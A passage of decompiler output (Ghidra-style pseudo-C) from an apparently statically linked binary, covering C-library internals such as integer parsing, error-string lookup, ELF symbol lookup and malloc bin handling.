    _DAT_0060b870 = *(undefined8 *)(puVar3 + 8);
    _DAT_0060b868 = lVar5 + *(long *)(puVar3 + 4);
    DAT_0060bf58 = &DAT_0060b860;
    DAT_0060b878 = *(long *)(puVar3 + 10);
    DAT_0060b880 = *(ulong *)(puVar3 + 0xc);
    DAT_0060bf70 = 1;
  }
  lVar8 = DAT_0060b878;
  DAT_0060b878 = (-(DAT_0060b878 + _DAT_0060b868) & DAT_0060b880 - 1) + DAT_0060b878;
  if (DAT_0060b880 < 8) {
    DAT_0060b880 = 8;
  }
  puVar9 = &DAT_0060b6c0;
  DAT_0060bf68 = DAT_0060b880;
  DAT_0060bf60 = DAT_0060b878 + 0x12f + DAT_0060b880 & 0xfffffffffffffff8;
  uVar7 = DAT_0060b880;
  if (0x1a0 < DAT_0060bf60) {
    in_R8 = 0xffffffffffffffff;
    puVar10 = (uint *)0x0;
    uVar7 = 3;
    syscall();
    puVar9 = (undefined *)0x9;
  }
  _DAT_0060b888 = DAT_0060b878;
  uVar4 = FUN_00405c46(puVar9,DAT_0060bf60,uVar7,lVar8,in_R8,puVar10);
  iVar2 = FUN_00405bfa(uVar4);
  if (iVar2 < 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  return uStack_8;
}


// ---------------------------------------------------------
// Function: FUN_00405e01 @ 00405e01
// ---------------------------------------------------------

void FUN_00405e01(uint param_1,long param_2)

{
  byte *pbVar1;
  char cVar2;
  ulong uVar3;
  ulong uVar4;
  char *pcVar5;
  
  uVar4 = 0;
  do {
    pbVar1 = &DAT_00409d60 + uVar4;
    uVar3 = uVar4 & 0xffffffff;
    if (*pbVar1 == 0) break;
    uVar4 = uVar4 + 1;
  } while (*pbVar1 != param_1);
  pcVar5 = "Illegal byte sequence";
  for (; (int)uVar3 != 0; uVar3 = (ulong)((int)uVar3 - 1)) {
    do {
      cVar2 = *pcVar5;
      pcVar5 = pcVar5 + 1;
    } while (cVar2 != '\0');
  }
  thunk_FUN_004067e7(pcVar5,*(undefined8 *)(param_2 + 0x28));
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405e36 @ 00405e36
// ---------------------------------------------------------

void FUN_00405e36(undefined8 param_1)

{
  long *in_FS_OFFSET;
  
  FUN_00405e01(param_1,*(undefined8 *)(*in_FS_OFFSET + 200));
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405e4b @ 00405e4b
// ---------------------------------------------------------

void FUN_00405e4b(void)

{
  syscall();
  do {
    syscall();
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00405e70 @ 00405e70
// ---------------------------------------------------------

ulong FUN_00405e70(long param_1,uint param_2,int param_3,ulong param_4)

{
  byte bVar1;
  byte *pbVar2;
  uint uVar3;
  int iVar4;
  undefined4 *puVar5;
  ulong uVar6;
  uint uVar7;
  ulong uVar8;
  byte *pbVar9;
  int iVar10;
  ulong uVar11;
  
  if (0x24 < param_2) goto LAB_00405f30;
  pbVar9 = *(byte **)(param_1 + 0xb8);
  uVar11 = (ulong)param_2;
  do {
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 < pbVar9) {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar3 = (uint)*pbVar2;
    }
    else {
      uVar3 = FUN_00406470(param_1);
      pbVar9 = *(byte **)(param_1 + 0xb8);
    }
  } while ((uVar3 - 9 < 5) || (uVar3 == 0x20));
  iVar10 = 0;
  if ((uVar3 - 0x2b & 0xfffffffd) == 0) {
    pbVar2 = *(byte **)(param_1 + 8);
    iVar10 = -(uint)(uVar3 == 0x2d);
    if (pbVar2 < pbVar9) {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar3 = (uint)*pbVar2;
      goto LAB_00405ef5;
    }
    uVar3 = FUN_00406470(param_1);
    pbVar9 = *(byte **)(param_1 + 0xb8);
    if ((param_2 & 0xffffffef) == 0) goto LAB_00405efe;
LAB_00405f70:
    if (param_2 <= (byte)(&DAT_0040a4e1)[(int)uVar3]) {
LAB_00405f1c:
      if (pbVar9 != (byte *)0x0) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      FUN_00406430(param_1,0);
LAB_00405f30:
      puVar5 = (undefined4 *)FUN_00400b9f();
      *puVar5 = 0x16;
      return 0;
    }
LAB_00405f7f:
    if (param_2 == 10) {
LAB_00405ff0:
      uVar8 = 0;
      while (uVar7 = uVar3 - 0x30, uVar7 < 10) {
        while( true ) {
          if (0x19999998 < (uint)uVar8) goto LAB_0040604e;
          uVar8 = (ulong)((uVar3 - 0x30) + (uint)uVar8 * 10);
          pbVar2 = *(byte **)(param_1 + 8);
          if (pbVar9 <= pbVar2) break;
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar3 = (uint)*pbVar2;
          uVar7 = *pbVar2 - 0x30;
          if (9 < uVar7) goto LAB_0040604e;
        }
        uVar3 = FUN_00406470(param_1);
        pbVar9 = *(byte **)(param_1 + 0xb8);
      }
LAB_0040604e:
      do {
        if (9 < uVar7) goto LAB_0040613b;
        if (0x1999999999999999 < uVar8) {
LAB_0040612c:
          if ((byte)(&DAT_0040a4e1)[(int)uVar3] < 10) {
            uVar11 = 10;
            goto LAB_00406215;
          }
          goto LAB_0040613b;
        }
        if ((ulong)~(long)(int)uVar7 < uVar8 * 10) goto LAB_0040612c;
        pbVar2 = *(byte **)(param_1 + 8);
        uVar8 = uVar8 * 10 + (long)(int)uVar7;
        if (pbVar2 < pbVar9) {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar3 = (uint)*pbVar2;
        }
        else {
          uVar3 = FUN_00406470(param_1);
          pbVar9 = *(byte **)(param_1 + 0xb8);
        }
        uVar7 = uVar3 - 0x30;
      } while( true );
    }
    uVar8 = 0;
    if ((param_2 - 1 & param_2) == 0) {
      uVar6 = (ulong)(byte)(&DAT_0040a4e1)[(int)uVar3];
      uVar7 = param_2 * 0x17 >> 5 & 7;
      goto LAB_004060b3;
    }
    while( true ) {
      bVar1 = (&DAT_0040a4e1)[(int)uVar3];
      if ((0x71c71c6 < (uint)uVar8) || (param_2 <= bVar1)) break;
      uVar8 = (ulong)((uint)uVar8 * param_2 + (uint)bVar1);
      pbVar2 = *(byte **)(param_1 + 8);
      if (pbVar2 < pbVar9) {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar3 = (uint)*pbVar2;
      }
      else {
        uVar3 = FUN_00406470(param_1);
        pbVar9 = *(byte **)(param_1 + 0xb8);
      }
    }
    while (bVar1 < param_2) {
      if ((0xffffffffffffffff / uVar11 < uVar8) ||
         (uVar8 = uVar8 * uVar11, uVar6 = ~(ulong)bVar1, uVar6 <= uVar8 && uVar8 - uVar6 != 0))
      goto LAB_00406215;
      pbVar2 = *(byte **)(param_1 + 8);
      uVar8 = uVar8 + bVar1;
      if (pbVar2 < pbVar9) {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar3 = (uint)*pbVar2;
      }
      else {
        uVar3 = FUN_00406470(param_1,0xffffffffffffffff,0xffffffffffffffff % uVar11);
        pbVar9 = *(byte **)(param_1 + 0xb8);
      }
      bVar1 = (&DAT_0040a4e1)[(int)uVar3];
    }
  }
  else {
LAB_00405ef5:
    if ((param_2 & 0xffffffef) != 0) goto LAB_00405f70;
LAB_00405efe:
    if (uVar3 != 0x30) {
      if (param_2 != 0) goto LAB_00405f70;
      if ((byte)(&DAT_0040a4e1)[(int)uVar3] < 10) goto LAB_00405ff0;
      goto LAB_00405f1c;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 < pbVar9) {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar3 = (uint)*pbVar2;
    }
    else {
      uVar3 = FUN_00406470(param_1);
      pbVar9 = *(byte **)(param_1 + 0xb8);
    }
    if ((uVar3 | 0x20) != 0x78) {
      if (param_2 == 0) {
        uVar7 = 5;
        uVar11 = 8;
        uVar6 = (ulong)(byte)(&DAT_0040a4e1)[(int)uVar3];
        goto LAB_004060b3;
      }
      goto LAB_00405f7f;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 < pbVar9) {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar3 = (uint)*pbVar2;
    }
    else {
      uVar3 = FUN_00406470(param_1);
      pbVar9 = *(byte **)(param_1 + 0xb8);
    }
    uVar6 = (ulong)(byte)(&DAT_0040a4e1)[(int)uVar3];
    if (0xf < (byte)(&DAT_0040a4e1)[(int)uVar3]) {
      if (pbVar9 == (byte *)0x0) {
        if (param_3 != 0) {
          return 0;
        }
      }
      else {
        if (param_3 != 0) {
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -2;
          return 0;
        }
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      FUN_00406430(param_1,0);
      return 0;
    }
    uVar7 = 3;
    uVar11 = 0x10;
LAB_004060b3:
    uVar8 = 0;
    bVar1 = (&DAT_0040a5e1)[uVar7];
    while( true ) {
      if ((0x7ffffff < (uint)uVar8) || ((uint)uVar11 <= (uint)uVar6)) break;
      uVar8 = (ulong)((uint)uVar8 << (bVar1 & 0x1f) | (uint)uVar6);
      pbVar2 = *(byte **)(param_1 + 8);
      if (pbVar2 < pbVar9) {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar3 = (uint)*pbVar2;
      }
      else {
        uVar3 = FUN_00406470(param_1);
        pbVar9 = *(byte **)(param_1 + 0xb8);
      }
      uVar6 = (ulong)(byte)(&DAT_0040a4e1)[(int)uVar3];
    }
    while ((uint)uVar6 < (uint)uVar11) {
      if (0xffffffffffffffffU >> (bVar1 & 0x3f) < uVar8) goto LAB_00406215;
      pbVar2 = *(byte **)(param_1 + 8);
      uVar8 = uVar8 << (bVar1 & 0x3f) | uVar6;
      if (pbVar2 < pbVar9) {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar3 = (uint)*pbVar2;
      }
      else {
        uVar3 = FUN_00406470(param_1);
        pbVar9 = *(byte **)(param_1 + 0xb8);
      }
      uVar6 = (ulong)(byte)(&DAT_0040a4e1)[(int)uVar3];
    }
  }
LAB_0040613b:
  if (pbVar9 != (byte *)0x0) goto LAB_00406140;
  goto LAB_00406145;
  while (*(byte **)(param_1 + 8) = pbVar2 + 1, (uint)(byte)(&DAT_0040a4e1)[*pbVar2] < (uint)uVar11)
  {
LAB_00406215:
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar9 <= pbVar2) {
      iVar4 = FUN_00406470(param_1);
      if ((uint)uVar11 <= (uint)(byte)(&DAT_0040a4e1)[iVar4]) break;
      pbVar9 = *(byte **)(param_1 + 0xb8);
      goto LAB_00406215;
    }
  }
  puVar5 = (undefined4 *)FUN_00400b9f();
  *puVar5 = 0x22;
  uVar8 = param_4;
  if ((param_4 & 1) == 0) {
    if (*(long *)(param_1 + 0xb8) == 0) {
      if (iVar10 != 0) goto LAB_0040614a;
      goto LAB_0040636a;
    }
  }
  else {
    iVar10 = 0;
    if (*(long *)(param_1 + 0xb8) == 0) goto LAB_0040614a;
  }
LAB_00406140:
  *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
LAB_00406145:
  if (param_4 <= uVar8) {
    if ((iVar10 == 0) && ((param_4 & 1) == 0)) {
LAB_0040636a:
      puVar5 = (undefined4 *)FUN_00400b9f();
      *puVar5 = 0x22;
      return param_4 - 1;
    }
    if (param_4 < uVar8) {
      puVar5 = (undefined4 *)FUN_00400b9f();
      *puVar5 = 0x22;
      return param_4;
    }
  }
LAB_0040614a:
  return (uVar8 ^ (long)iVar10) - (long)iVar10;
}


// ---------------------------------------------------------
// Function: FUN_00406430 @ 00406430
// ---------------------------------------------------------

void FUN_00406430(long param_1,long param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = *(long *)(param_1 + 0x10);
  *(long *)(param_1 + 0xc0) = param_2;
  lVar2 = lVar1 - *(long *)(param_1 + 8);
  *(long *)(param_1 + 200) = lVar2;
  if ((param_2 != 0) && (param_2 < lVar2)) {
    lVar1 = param_2 + *(long *)(param_1 + 8);
  }
  *(long *)(param_1 + 0xb8) = lVar1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00406470 @ 00406470
// ---------------------------------------------------------

undefined8 FUN_00406470(long param_1)

{
  undefined8 uVar1;
  long lVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  
  if ((*(long *)(param_1 + 0xc0) == 0) || (*(long *)(param_1 + 200) < *(long *)(param_1 + 0xc0))) {
    uVar1 = FUN_004085b3(param_1);
    if (-1 < (int)(uint)uVar1) {
      if (*(long *)(param_1 + 0xc0) == 0) {
        lVar3 = *(long *)(param_1 + 0x10);
        lVar2 = *(long *)(param_1 + 8);
        lVar4 = lVar3;
      }
      else {
        lVar3 = *(long *)(param_1 + 0x10);
        lVar2 = *(long *)(param_1 + 8);
        lVar5 = *(long *)(param_1 + 0xc0) - *(long *)(param_1 + 200);
        lVar4 = lVar3;
        if (lVar5 <= lVar3 - lVar2) {
          lVar4 = lVar2 + -1 + lVar5;
        }
      }
      *(long *)(param_1 + 0xb8) = lVar4;
      if (lVar3 != 0) {
        *(long *)(param_1 + 200) = *(long *)(param_1 + 200) + (lVar3 - lVar2) + 1;
      }
      if ((uint)uVar1 != (uint)*(byte *)(lVar2 + -1)) {
        *(char *)(lVar2 + -1) = (char)uVar1;
      }
      return uVar1;
    }
  }
  *(undefined8 *)(param_1 + 0xb8) = 0;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00406520 @ 00406520
// ---------------------------------------------------------

long FUN_00406520(undefined8 param_1,undefined8 param_2)

{
  long lVar1;
  int iVar2;
  long *plVar3;
  undefined8 *puVar4;
  long lVar5;
  ulong uVar6;
  uint *puVar7;
  int *piVar8;
  uint *puVar9;
  uint *puVar10;
  long lVar11;
  uint *puVar12;
  uint *puVar13;
  uint *puVar14;
  ulong uVar15;
  uint *puVar16;
  uint *puVar17;
  uint uVar18;
  uint *puVar19;
  uint *puVar20;
  
  lVar5 = *DAT_0060bf50;
  if (lVar5 == 0x21) {
    lVar5 = 8;
  }
  else {
    lVar11 = 0;
    do {
      lVar1 = lVar11;
      if (lVar5 == 0) {
        return 0;
      }
      lVar11 = lVar1 + 2;
      lVar5 = DAT_0060bf50[lVar11];
    } while (lVar5 != 0x21);
    lVar5 = lVar1 * 8 + 0x18;
  }
  lVar5 = *(long *)((long)DAT_0060bf50 + lVar5);
  if (lVar5 != 0) {
    uVar15 = (ulong)*(ushort *)(lVar5 + 0x38);
    piVar8 = (int *)(lVar5 + *(long *)(lVar5 + 0x20));
    if (uVar15 != 0) {
      puVar4 = (undefined8 *)0x0;
      uVar6 = 0;
      lVar11 = -1;
      do {
        while (*piVar8 == 1) {
          uVar6 = uVar6 + 1;
          lVar11 = (lVar5 + *(long *)(piVar8 + 2)) - *(long *)(piVar8 + 4);
          piVar8 = (int *)((long)piVar8 + (ulong)*(ushort *)(lVar5 + 0x36));
          if (uVar6 == uVar15) goto LAB_004065de;
        }
        if (*piVar8 == 2) {
          puVar4 = (undefined8 *)(lVar5 + *(long *)(piVar8 + 2));
        }
        uVar6 = uVar6 + 1;
        piVar8 = (int *)((long)piVar8 + (ulong)*(ushort *)(lVar5 + 0x36));
      } while (uVar6 != uVar15);
LAB_004065de:
      if (((puVar4 != (undefined8 *)0x0) && (lVar11 != -1)) &&
         (puVar10 = (uint *)*puVar4, puVar10 != (uint *)0x0)) {
        puVar20 = (uint *)0x0;
        puVar19 = (uint *)0x0;
        plVar3 = puVar4 + 1;
        puVar12 = (uint *)0x0;
        puVar13 = (uint *)0x0;
        puVar17 = (uint *)0x0;
LAB_0040662f:
        do {
          puVar9 = (uint *)(lVar11 + *plVar3);
          puVar7 = puVar12;
          puVar14 = puVar13;
          puVar16 = puVar9;
          if (puVar10 != (uint *)0x6) {
            puVar16 = puVar17;
            if (puVar10 < (uint *)0x7) {
              puVar7 = puVar9;
              if ((puVar10 != (uint *)0x4) && (puVar7 = puVar12, puVar10 == (uint *)0x5)) {
                puVar19 = puVar9;
              }
            }
            else {
              puVar14 = puVar9;
              if (puVar10 != (uint *)0x6ffffff0) {
                if (puVar10 == (uint *)0x6ffffffc) {
                  puVar20 = puVar9;
                }
                puVar10 = (uint *)plVar3[1];
                plVar3 = plVar3 + 2;
                puVar14 = puVar13;
                if (puVar10 == (uint *)0x0) break;
                goto LAB_0040662f;
              }
            }
          }
          puVar10 = (uint *)plVar3[1];
          plVar3 = plVar3 + 2;
          puVar12 = puVar7;
          puVar13 = puVar14;
          puVar17 = puVar16;
        } while (puVar10 != (uint *)0x0);
        if ((puVar19 != (uint *)0x0 && puVar16 != (uint *)0x0) && (puVar7 != (uint *)0x0)) {
          uVar18 = puVar7[1];
          if (puVar20 == (uint *)0x0) {
            puVar14 = puVar10;
          }
          if (uVar18 != 0) {
            do {
              if ((((0x27U >> ((byte)puVar16[1] & 0xf) & 1) != 0) &&
                  ((0x406U >> ((byte)puVar16[1] >> 4) & 1) != 0)) &&
                 (*(short *)((long)puVar16 + 6) != 0)) {
                iVar2 = FUN_004088c0(param_2,(ulong)*puVar16 + (long)puVar19);
                if (iVar2 == 0) {
                  if (puVar14 == (uint *)0x0) {
LAB_004067c1:
                    return lVar11 + *(long *)(puVar16 + 2);
                  }
                  puVar12 = puVar20;
                  while (((*puVar12 & 0x10000) != 0 ||
                         ((*(ushort *)((long)puVar14 + (long)puVar10 * 2) & 0x7fff) !=
                          ((ushort)puVar12[1] & 0x7fff)))) {
                    if (puVar12[4] == 0) goto LAB_00406785;
                    puVar12 = (uint *)((long)puVar12 + (ulong)puVar12[4]);
                  }
                  iVar2 = FUN_004088c0(param_1,(ulong)*(uint *)((long)puVar12 + (ulong)puVar12[3]) +
                                               (long)puVar19);
                  if (iVar2 == 0) goto LAB_004067c1;
                }
LAB_00406785:
                uVar18 = puVar7[1];
              }
              puVar10 = (uint *)((long)puVar10 + 1);
              puVar16 = puVar16 + 6;
            } while (puVar10 < (uint *)(ulong)uVar18);
          }
        }
      }
      return 0;
    }
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004067cd @ 004067cd
// ---------------------------------------------------------

undefined1  [16]
FUN_004067cd(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_4;
  auVar1._0_8_ = param_1;
  return auVar1;
}


// ---------------------------------------------------------
// Function: FUN_004067e7 @ 004067e7
// ---------------------------------------------------------

undefined8 FUN_004067e7(undefined8 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: thunk_FUN_004067e7 @ 004067eb
// ---------------------------------------------------------

undefined8 thunk_FUN_004067e7(undefined8 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00406810 @ 00406810
// ---------------------------------------------------------

undefined8 FUN_00406810(ulong param_1,ulong param_2)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined8 uVar3;
  undefined4 *puVar4;
  
  if ((param_2 != 0) &&
     (auVar1._8_8_ = 0, auVar1._0_8_ = param_2,
     auVar2 = ZEXT816(0) << 0x40 | ZEXT816(0xffffffffffffffff), SUB168(auVar2 / auVar1,0) < param_1)
     ) {
    puVar4 = (undefined4 *)FUN_00400b9f(param_1,param_2,SUB168(auVar2 % auVar1,0));
    *puVar4 = 0xc;
    return 0;
  }
  uVar3 = FUN_00407520(param_1 * param_2);
  return uVar3;
}


// ---------------------------------------------------------
// Function: FUN_00406990 @ 00406990
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00406a6f) */
/* WARNING: Removing unreachable block (ram,0x00406bee) */

undefined1  [16] FUN_00406990(long param_1,undefined8 param_2,ulong param_3)

{
  uint *puVar1;
  ulong *puVar2;
  uint uVar3;
  byte bVar4;
  undefined1 auVar5 [16];
  ulong uVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  long lVar10;
  ulong uVar11;
  ulong uVar12;
  undefined1 auVar13 [16];
  
  do {
    uVar9 = *(ulong *)(param_1 + 8);
    do {
      if ((uVar9 & 1) != 0) {
        auVar5._8_8_ = 0;
        auVar5._0_8_ = param_3;
        return auVar5 << 0x40;
      }
      uVar6 = (uVar9 >> 5) - 1;
      if (uVar6 < 0x21) {
        uVar11 = (ulong)(int)uVar6;
        lVar10 = uVar6 * 0x18;
        lVar7 = lVar10 + 8;
        uVar12 = uVar11;
      }
      else if (uVar6 < 0x200) {
        uVar12 = (ulong)(byte)(&DAT_0040a5fc)[uVar6 >> 3];
        uVar11 = (ulong)(int)(uint)(byte)(&DAT_0040a5fc)[uVar6 >> 3];
        lVar10 = uVar12 * 0x18;
        lVar7 = lVar10 + 8;
      }
      else if (uVar6 < 0x1c01) {
        uVar12 = (ulong)((byte)(&DAT_0040a5fc)[uVar6 >> 7] + 0x10);
        uVar11 = (ulong)(int)((byte)(&DAT_0040a5fc)[uVar6 >> 7] + 0x10);
        lVar10 = uVar11 * 0x18;
        lVar7 = lVar10 + 8;
      }
      else {
        lVar7 = 0x5f0;
        lVar10 = 0x5e8;
        uVar12 = 0x3f;
        uVar11 = 0x3f;
      }
      puVar1 = (uint *)((long)&DAT_0060b8c0 + lVar7);
      if (DAT_0060bf4c == 0) {
        uVar6 = uVar9;
        if (*(long *)(&DAT_0060b8d0 + uVar11 * 0x18) != 0) goto LAB_00406b80;
LAB_00406a0c:
        *(long *)(&DAT_0060b8d8 + uVar11 * 0x18) = (long)&DAT_0060b8c0 + lVar10;
        *(long *)(&DAT_0060b8d0 + uVar11 * 0x18) = (long)&DAT_0060b8c0 + lVar10;
      }
      else {
        LOCK();
        uVar3 = *(uint *)((long)&DAT_0060b8c0 + lVar7);
        *(uint *)((long)&DAT_0060b8c0 + lVar7) = 1;
        UNLOCK();
        while (uVar3 != 0) {
          FUN_0040896b(puVar1,lVar7 + 0x60b8c4,1,1);
          LOCK();
          uVar3 = *puVar1;
          *puVar1 = 1;
          UNLOCK();
        }
        if (*(long *)(&DAT_0060b8d0 + uVar11 * 0x18) == 0) {
          uVar6 = *(ulong *)(param_1 + 8);
          goto LAB_00406a0c;
        }
        uVar6 = *(ulong *)(param_1 + 8);
      }
      if (uVar9 == uVar6) {
LAB_00406b80:
        lVar10 = *(long *)(param_1 + 0x18);
        lVar8 = *(long *)(param_1 + 0x10);
        if (lVar10 == lVar8) {
          bVar4 = (byte)uVar12 & 0x3f;
          LOCK();
          DAT_0060b8c0 = DAT_0060b8c0 & (-2L << bVar4 | 0xfffffffffffffffeU >> 0x40 - bVar4);
          UNLOCK();
          lVar10 = *(long *)(param_1 + 0x18);
          lVar8 = *(long *)(param_1 + 0x10);
          uVar9 = *(ulong *)(param_1 + 8);
        }
        *(long *)(lVar10 + 0x10) = lVar8;
        lVar8 = *(long *)(param_1 + 0x10);
        *(long *)(lVar8 + 0x18) = lVar10;
        *(ulong *)(param_1 + 8) = uVar9 | 1;
        uVar3 = *puVar1;
        puVar2 = (ulong *)(param_1 + (uVar9 & 0xfffffffffffffffe));
        *puVar2 = *puVar2 | 1;
        if (uVar3 != 0) {
          *puVar1 = 0;
          LOCK();
          UNLOCK();
          if (*(int *)((long)&DAT_0060b8c0 + lVar7 + 4) != 0) {
            lVar8 = 1;
            syscall();
          }
        }
        auVar13._8_8_ = lVar8;
        auVar13._0_8_ = 1;
        return auVar13;
      }
      param_3 = (ulong)*puVar1;
      uVar9 = uVar6;
    } while (*puVar1 == 0);
    *puVar1 = 0;
    LOCK();
    UNLOCK();
    if (*(int *)((long)&DAT_0060b8c0 + lVar7 + 4) != 0) {
      param_3 = 1;
      syscall();
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00406c50 @ 00406c50
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00406d2e) */
/* WARNING: Removing unreachable block (ram,0x00406eb4) */

undefined1  [16] FUN_00406c50(ulong *param_1,undefined8 param_2,ulong param_3)

{
  uint *puVar1;
  uint uVar2;
  byte bVar3;
  undefined1 auVar4 [16];
  ulong uVar5;
  long lVar6;
  long lVar7;
  ulong uVar8;
  ulong uVar9;
  long lVar10;
  ulong uVar11;
  undefined1 auVar12 [16];
  
  do {
    uVar9 = *param_1;
    do {
      if ((uVar9 & 1) != 0) {
        auVar4._8_8_ = 0;
        auVar4._0_8_ = param_3;
        return auVar4 << 0x40;
      }
      uVar5 = (uVar9 >> 5) - 1;
      if (uVar5 < 0x21) {
        uVar11 = (ulong)(int)uVar5;
        lVar10 = uVar5 * 0x18;
        lVar6 = lVar10 + 8;
        uVar8 = uVar11;
      }
      else if (uVar5 < 0x200) {
        uVar8 = (ulong)(byte)(&DAT_0040a5fc)[uVar5 >> 3];
        uVar11 = (ulong)(int)(uint)(byte)(&DAT_0040a5fc)[uVar5 >> 3];
        lVar10 = uVar8 * 0x18;
        lVar6 = lVar10 + 8;
      }
      else if (uVar5 < 0x1c01) {
        uVar8 = (ulong)((byte)(&DAT_0040a5fc)[uVar5 >> 7] + 0x10);
        uVar11 = (ulong)(int)((byte)(&DAT_0040a5fc)[uVar5 >> 7] + 0x10);
        lVar10 = uVar11 * 0x18;
        lVar6 = lVar10 + 8;
      }
      else {
        lVar10 = 0x5e8;
        lVar6 = 0x5f0;
        uVar8 = 0x3f;
        uVar11 = 0x3f;
      }
      puVar1 = (uint *)((long)&DAT_0060b8c0 + lVar6);
      if (DAT_0060bf4c == 0) {
        uVar5 = uVar9;
        if (*(long *)(&DAT_0060b8d0 + uVar11 * 0x18) != 0) goto LAB_00406e40;
LAB_00406ccb:
        *(long *)(&DAT_0060b8d8 + uVar11 * 0x18) = (long)&DAT_0060b8c0 + lVar10;
        *(long *)(&DAT_0060b8d0 + uVar11 * 0x18) = (long)&DAT_0060b8c0 + lVar10;
      }
      else {
        LOCK();
        uVar2 = *(uint *)((long)&DAT_0060b8c0 + lVar6);
        *(uint *)((long)&DAT_0060b8c0 + lVar6) = 1;
        UNLOCK();
        while (uVar2 != 0) {
          FUN_0040896b(puVar1,lVar6 + 0x60b8c4,1,1);
          LOCK();
          uVar2 = *puVar1;
          *puVar1 = 1;
          UNLOCK();
        }
        if (*(long *)(&DAT_0060b8d0 + uVar11 * 0x18) == 0) {
          uVar5 = *param_1;
          goto LAB_00406ccb;
        }
        uVar5 = *param_1;
      }
      if (uVar9 == uVar5) {
LAB_00406e40:
        uVar9 = uVar9 & 0xfffffffffffffffe;
        lVar10 = *(long *)((long)param_1 + (0x18 - uVar9));
        lVar7 = *(long *)((long)param_1 + (0x10 - uVar9));
        if (lVar10 == lVar7) {
          bVar3 = (byte)uVar8 & 0x3f;
          LOCK();
          DAT_0060b8c0 = DAT_0060b8c0 & (-2L << bVar3 | 0xfffffffffffffffeU >> 0x40 - bVar3);
          UNLOCK();
          lVar10 = *(long *)((long)param_1 + (0x18 - uVar9));
          lVar7 = *(long *)((long)param_1 + (0x10 - uVar9));
        }
        *(long *)(lVar10 + 0x10) = lVar7;
        *(long *)(*(long *)((long)param_1 + (0x10 - uVar9)) + 0x18) = lVar10;
        uVar5 = *(ulong *)((long)param_1 + (8 - uVar9));
        uVar8 = uVar5 | 1;
        *(ulong *)((long)param_1 + (8 - uVar9)) = uVar8;
        param_1 = (ulong *)((long)param_1 + ((uVar5 & 0xfffffffffffffffe) - uVar9));
        *param_1 = *param_1 | 1;
        if (*puVar1 != 0) {
          *puVar1 = 0;
          LOCK();
          UNLOCK();
          if (*(int *)((long)&DAT_0060b8c0 + lVar6 + 4) != 0) {
            uVar8 = 1;
            syscall();
          }
        }
        auVar12._8_8_ = uVar8;
        auVar12._0_8_ = 1;
        return auVar12;
      }
      param_3 = (ulong)*puVar1;
      uVar9 = uVar5;
    } while (*puVar1 == 0);
    *puVar1 = 0;
    LOCK();
    UNLOCK();
    if (*(int *)((long)&DAT_0060b8c0 + lVar6 + 4) != 0) {
      param_3 = 1;
      syscall();
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00406f00 @ 00406f00
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004070dd) */
/* WARNING: Removing unreachable block (ram,0x00407001) */
/* WARNING: Removing unreachable block (ram,0x0040701b) */
/* WARNING: Removing unreachable block (ram,0x004074ed) */
/* WARNING: Removing unreachable block (ram,0x004072f4) */

undefined8 * FUN_00406f00(long param_1)

{
  ulong *puVar1;
  int *piVar2;
  ulong uVar3;
  bool bVar4;
  int iVar5;
  long lVar6;
  ulong uVar7;
  undefined4 *puVar8;
  uint uVar9;
  long lVar10;
  uint uVar11;
  ulong uVar12;
  long lVar13;
  undefined8 *puVar14;
  undefined8 *puVar15;
  long lVar16;
  ulong uVar17;
  ulong local_60;
  ulong local_58;
  byte local_50;
  int local_4c;
  ulong local_40 [2];
  
  if (param_1 - 1U < 0x7fffffffffffefe0) {
    local_58 = param_1 + 0x2fU & 0xffffffffffffffe0;
    if (0x38000 < local_58) {
      uVar12 = local_58 + 0x100f & 0xfffffffffffff000;
      lVar6 = FUN_00407d6a(0,uVar12,3,0x22,0xffffffff,0);
      if (lVar6 == -1) {
        return (undefined8 *)0x0;
      }
      *(undefined8 *)(lVar6 + 0x10) = 0x10;
      *(ulong *)(lVar6 + 0x18) = uVar12 - 0x10;
      return (undefined8 *)(lVar6 + 0x20);
    }
    uVar17 = param_1 + 0x2fU >> 5;
    uVar12 = uVar17 - 1;
    if (uVar12 < 0x21) {
      local_4c = (int)uVar12;
      local_60 = -1L << ((byte)uVar12 & 0x3f);
    }
    else {
      uVar17 = uVar17 - 2;
      if (uVar17 < 0x200) {
        local_4c = (byte)(&DAT_0040a5fc)[uVar17 >> 3] + 1;
      }
      else {
